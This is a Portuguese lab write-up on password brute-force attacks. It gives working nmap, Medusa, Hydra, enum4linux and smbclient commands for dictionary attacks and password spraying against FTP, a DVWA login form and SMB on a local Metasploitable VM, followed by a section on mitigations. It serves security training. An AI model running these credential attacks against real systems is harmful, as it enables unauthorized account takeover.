# Criando um ataque de brute force de senhas com Medusa e Kali Linux

## Tipos de autenticação

- Stateless: modelo em que cada requisição lançada ao servidor carrega consigo todas as informações necessárias para verificar a identidade do usuário. O servidor não lembra quem você é entre uma requisição e outra. Extremamente vulnerável a um ataque de brute force, pois não exige manter seções e cookies. Sobrecarrega o sistema. Inviável na prática.

- Stateful: após as credenciais o servidor envia um identificador, geralmente um cookie de sessão, armazenado pelo navegador e enviado automaticamente em todas as próximas requisições. O ataque de brute force se concentra no formulário de login do site. Soluções como captcha e MFA ajudar a evitar esse tipo de ataque.

- Federada: a autenticação é delegada para um provedor de identidade confiável, como Google ou Microsoft. O ataque de brute force seria direcionado ao provedor de identidade, que possuem diversas camadas de segurança.

## Tipos de ataque

- Força bruta: testa todas as combinações válidas de senha. Inviável para senhas que não sejam muito curtas.
- Ataques de dicionário: usa um arquivo de texto (word list) que contém combinações frequentemente usadas por humano, como senhas comuns, nomes próprios e outras combinações frequentes de caracteres.
- Ataque híbrido: parte de uma word list e aplica modificações inteligentes nas palavras (mangling rules) para gerar mais combinações prováveis. Por exemplo, trocar a letra o por @ e a letra S por $, adicionar datas e caracteres especiais, ou concatenar lista de palavras (junção de lista), uma contendo nomes e outra contendo anos. Ter informações prévias sobre o usuário alvo ajuda.
- Password spraying: o atacante tenta uma senha comum para vários usuários diferentes.
- Credential stuffing: usa credenciais vazadas para tentar obter acesso a outros serviços.

## Kali Linux

Algumas das principais ferramentas:

- Hydra: ferramenta baseada em rede popular para ataque brute force. Compatibilidade com mais de 50 protocolos diferentes. Capacidade para realizar ataques com múltiplas threads. Menos eficiente, porém, para ataques offline, como quebra de hashes.

- Ncrack: pode ser integrado automaticamente com o nmap. Permite identificar quais serviços estão rodando no servidor antes de iniciar o ataque. Lida com múltiplos hosts simultaneamente ajustando o número de threads de acordo com a resposta da rede. Suporta vários protocolos. Otimização para latência de rede e largura de banda. Ideal para ambiente corporativo e redes distribuídas maiores. Possui modo stealth, que o torna menos visível a sistemas de detecção. Não adaptado com integrações mais complexas, com tokens, html, e por aí vai.

- John the Ripper (JtR): para quebra de senhas offline, quando já se possui a hash da senha. Possui suporte a diversos tipos de hashes. Para lidar com arquivos protegidos. Suporta ataque de força bruta, de dicionário e híbrido.

- WPScan: auditar e atacar instalações do Wordpress, identificando vulnerabilidades e realizando ataques de força bruta. Integração com banco de dados de vulnerabilidades online mantido pela própria WPSscan. Limitado ao ecossistema Wordpress.

- Patator: voltada a usuários a mais experientes. Altamente configurável. Modular e suporta múltiplos protocolos.

- Medusa: ferramenta para ataques de rede com foco em alta velocidade e boa escalabilidade. Otimizada para trabalhar com múltiplas threads. Permite usar parâmetros personalizados de acordo com o protocolo. Não adaptada a certo tipos de ataques, como ataques web voltados a formulários dinâmicos.

# Prática

## Objetivo

Implementar, documentar e compartilhar um projeto prático utilizando Kali Linux e a ferramenta Medusa, em conjunto com ambientes vulneráveis (Metasploitable 2 e DVWA, neste caso), para simular cenários de ataque de força bruta e exercitar medidas de prevenção.

## Kali Linux e Metasploitable:

Metasploitable é uma máquina virtual Linux com várias vulnerabilidades, feita para treinamento em cibersegurança.
Kali Linux e Metasploitable rodando ao mesmo tempo no VirtualBox ambos com vonfiguração de rede como host-only.

### Cenário 1: ataque FTP a um servidor STP antigo e com falhas de segurança.

Obtendo o IP do alvo (máquina virtual local Metasploitable):

![IP do alvo](/images/metasploitable-ip.png)

- Etapa 1: enumeração. Descobrir quais serviços estão disponíveis no alvo.
  No Kali Linux, usar o nmap escanear o alvo, verificando as portas 21, 22, 80, 445 e 139.

```
nmap -sV -p 21,22,80,445,139 192.168.56.102
```

-sV tenta identificar a versão do serviço rodando naquela porta.

Tentar conectar com o ftp usando o comando:

```
ftp 192.168.56.102
```

![nmap-ftp](/images/nmap-ftp.png)

O serviço está ativo, porém protegido por senha.

- Etapa 2: criar nomes de usuários e senhas comuns em diferentes arquivos

```
echo -e 'user\nmsadmin\nmsfadmin\nroot' > users.txt
echo -e '123456\npassword\nqwerty\nmsdamin' > pass.txt
```

![users e passwords](/images/arquivos-login.png)

- Etapa 3: usando o Medusa para tentar o ataque de dicionário:

```
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6
```

-t 6 indica o uso de 6 threads simultâneas

![usando o medusa](/images/medusa.png)

É possível usar o '>' para redirecionar para um arquivo, procure por "success" ou "account found"

```
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M ftp -t 6 > output.txt
nano output.txt
```

![procurando no output-txt](images/nano.png)

Neste caso a combinação de usuário msfadmin e senha msfadmin funcionou.

![Sucesso 1](/images/sucesso1.png)

### Cenário 2: ataque de força bruta em formulários de login web

- Etapa 1: descobrindo os parâmetros do servidor

Será usado o DVWA(Damn Vulnerable Web Application).

Na máquina virtual Kali acesse via browser o endereço para ver o formulário de login:

```
192.168.56.102/dvwa/login.php
```

Acesse a Web Developer Tools e clique em Network. Preencha os campos com um usuário e senha qualquer e veja os parâmetros que o servidor espera receber (username, password e Login) e que a resposta contém "Login failed" quando há falha de login.

![Login e Developer Tools](images/login.png)

- Etapa 2: criando wordlists

```
echo -e 'user\nmsadmin\nmsfadmin\nroot' > users.txt
echo -e '123456\npassword\nqwerty\nmsdamin' > pass.txt
```

- Etapa 3: usando o Medusa para o ataque de força bruta

Utilize o comando a seguir, usando o que foi obtido nos passos anteriores:

```
medusa -h 192.168.56.102 -U users.txt -P pass.txt -M http \
-m PAGE:'/dvwa/login.php' \
-m FORM:'username=^USER^&password=^PASS^&Login=Login' \
-m 'FAIL=Login failed' -t 6 > output.txt
```

Após o login ter sido efetuado com sucesso, todas as requisições não irão mais conter o "Login failed" e retornarão como credenciais válidas. As credenciais reais para o site estarão entre aquelas cuja linha contenha "[SUCCESS]", provavelmente a primeira. Abra o arquivo output.txt no bloco de notas e procure por esse termo

Alternativamente, caso o método acima não funcione, é possível usar o hydra com o seguinte comando:

```
hydra -L users.txt -P pass.txt 192.168.56.102 http-post-form "/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:Login failed"

```

![Hydra resultado](images/hydra-http.png)

### Cenário 3: ataque em cadeia (enumeração SMB e password spraying)

SMB: serviço do Windows para compartilhar recursos em redes internas usando o Samba.
Situação: acesso a rede interna já obtido, descoberta de um servidor SMB ativo.
Objetivo: obter usuários do sistema e testar senhas fracas, sem ser bloqueado pelo sistema.
Password spraying: testa uma senha comum para todos os usuários válidos. Espera um tempo, testa outra, e assim por diante.

- Etapa 1: enumeração de usuários

Será usada a ferramenta enum4linux interagindo com o protocolo SMB.

```
enum4linux -a 192.168.56.102 | tee enum4_output.txt
```

-a ativa todas as técnicas possíveis de enumeração. A saída é gravada no arquivo enum4_output.txt e ao mesmo tempo exibida no terminal.

![saída do enum4linux](images/enum4linux.png)

Ache as contas do sistema remoto procurando por "user:" no arquivo

- Etapa 2: criando uma lista de usuários

Execute os comandos

```
echo -e "user\nmsfadmin\nservice" > smb_users.txt
echo -e "password\n123456\nWelcome123\nmsfadmin" > senhas_spray.txt
```

- Etapa 3: ataque com Medusa

```
medusa -h 192.168.56.102 -U smb_users.txt -P senhas_spray.txt -M smbnt -t 2 -T 50 | tee output.txt
```

-T 50 significa até 50 hosts em paralelo. Não relevante neste laboratório, mas essencial em situações reais.
Esse ataque vai fazer 3 usuários por 4 senhas cada, ou seja, 12 tentativas de login com um login de 5s por tentativa.
Procure por "ACCOUNT FOUND" no arquivo output.txt. O usuário msfadmin com senha msfadmin é encontrado, com privilégios administrativos.

![medusa samba](/images/medusa-samba.png)

Verifando as credenciais:

```
smbclient -L //192.168.56.102 -U msfadmin
```

Será exibida uma lista de compartilhamento após inserir a senha se o ataque for bem-sucedido.

# Mitigação

Para mitigar os ataques de força bruta como os feitos neste laboratório a ideia geral é tornar tentativas automatizadas lentas, caras ou inúteis. Os ataques desse tipo dependem de volume e paralelismo.

- **Limitar tentativas de login:** definir bloqueios após várias falhas consecutivas, por conta ou por IP. Ferramentas comuns: no SSH Linux, usar Fail2ban ou pam_tally2 / faillock, em aplicações web, usar rate limiting por IP, usuário e sessão.

- **Rate limiting:** Limitar requisições por tempo (5 logins por minuto e 20 por hora por usuário, por exemplo). Ferramentas comuns: Nginx(limit_req), Apache HTTP Server modules, API gateways.

- **MFA: ** autenticação por dois fatores. Mesmo que a senha seja descoberta o invasor não conseguirá usá-la. Ferramentas comuns: Google Authenticator, Microsoft Authenticator, hardware keys, push notifications, Google Authenticator PAM (para ssh).

- **Senhas fortes e políticas inteligentes: ** Wordlists exploram senhas previsíveis. Não deixe que seja possível aos usuários e administradores usá-las e bloqueie senhas expostas em vazamentos.

- **Desabilitar autenticação por senha quando possível**: especialmente em SSH. Por exemplo, usar autenticação por chave pública.

- **CAPTCHA ou desafios adaptativos:** após algumas falhas ou se for encontrado comportamento suspeito, com desafio extra. Exemplo de comportamento suspeito: login de IP novo, muitas tentativas em curto espaço de tempo.

- **Monitoramento e alertas:** ataques de força bruta deixam rastros claros (muitas falhas de autenticação e vários usuários testados pelo mesmo IP). Monitore os logs. Ferramentas: Wazuh, Splunk, ELK Stack.

- **Restringir o acessor por IP ou VPN:** whitelist de IPs, VPN obrigatória, geoblocking(se o serviço é interno). Firewall.

- **Honeypots:** usar serviços falsos para detectar scanners e assim lidar com eles de modo mais efetivo caso eles tentem atacar o seu sistema. Ferramenta: Cowrie (SSH/Telnet).

- **Não expor serviços desnecessários** se não precisar estar público ou não estiver sendo usado, não deixe exposto.
